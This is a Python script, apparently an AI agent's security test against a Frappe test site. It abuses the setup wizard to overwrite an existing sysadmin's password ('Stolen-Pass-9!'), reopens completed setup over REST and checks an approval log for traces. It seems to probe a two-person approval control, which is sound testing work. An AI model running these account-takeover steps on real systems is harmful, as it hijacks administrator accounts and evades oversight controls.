exec(open("/private/tmp/claude-501/s/566968045456/scratchpad/hp/p1.py").read().split("a=Frappe()")[0])
def login(u,p):
    try: Frappe(u,p); return True
    except FrappeError: return False
def who(c): return c.call("frappe.auth.get_logged_user")
W="frappe.desk.page.setup_wizard.setup_wizard."
base={"language":"English","country":"Uzbekistan","timezone":"Asia/Tashkent","currency":"UZS","company_name":"2B Test Co","company_abbr":"TBT","chart_of_accounts":"Standard","fy_start_date":"2026-01-01","fy_end_date":"2026-12-31"}
V="sysadmin2@policy.test"
a=Frappe()
sh("A. first-time wizard, Administrator names EXISTING user sysadmin2 + password",lambda:a.call(W+"setup_complete",args={**base,"full_name":"sysadmin2","email":V,"password":"Stolen-Pass-9!"}))
print("   session is now:",who(a)," stolen works:",login(V,"Stolen-Pass-9!")," own works:",login(V,PWD))
a=Frappe()
print("setup complete:",a.get("System Settings","System Settings").get("setup_complete"),a.get_list("Company"))
L=lambda n: [(r["action"],r["reference_name"],(r["comment"] or "")[:110]) for r in a.get_list("TwoB Approval Log",[],["action","reference_name","comment","creation"],limit=0)][-n:]
def lastlog(n=6):
    rows=a._check(a.s.get(a.base+"/api/resource/TwoB Approval Log",params={"fields":json.dumps(["action","reference_name","comment"]),"order_by":"creation desc","limit_page_length":n}))["data"]
    for r in rows: print("     log:",r["action"],"|",r["reference_name"],"|",(r["comment"] or "")[:120])
lastlog()
# B: after setup is complete, reopen it?
ia=a.get("Installed Applications","Installed Applications")
print([(r["app_name"],r["is_setup_complete"],r.get("has_setup_wizard")) for r in ia["installed_applications"]])
if login(V,"Stolen-Pass-9!"): V="sysadmin@policy.test"
def wiz(): return a.call(W+"setup_complete",args={**base,"full_name":V.split("@")[0],"email":V,"password":"Stolen-Pass-8!"})
sh("B0. wizard again when complete",wiz); print("   stolen works:",login(V,"Stolen-Pass-8!"))
rows=[{**r,"is_setup_complete":0} if r["app_name"]=="frappe" else r for r in ia["installed_applications"]]
sh("B1. Administrator reopens setup over REST (Installed Applications)",lambda:a.update("Installed Applications","Installed Applications",{"installed_applications":rows}) and "saved")
sh("B1b. ... child row set_value",lambda:a.call("frappe.client.set_value",doctype="Installed Application",name=[r["name"] for r in ia["installed_applications"] if r["app_name"]=="frappe"][0],fieldname="is_setup_complete",value=0) and "saved")
print([(r["app_name"],r["is_setup_complete"]) for r in a.get("Installed Applications","Installed Applications")["installed_applications"]])
sh("B2. wizard again, existing administrator + password",wiz)
print("   session is now:",who(a)," stolen works:",login(V,"Stolen-Pass-8!")," own works:",login(V,PWD))
a=Frappe(); lastlog(8)
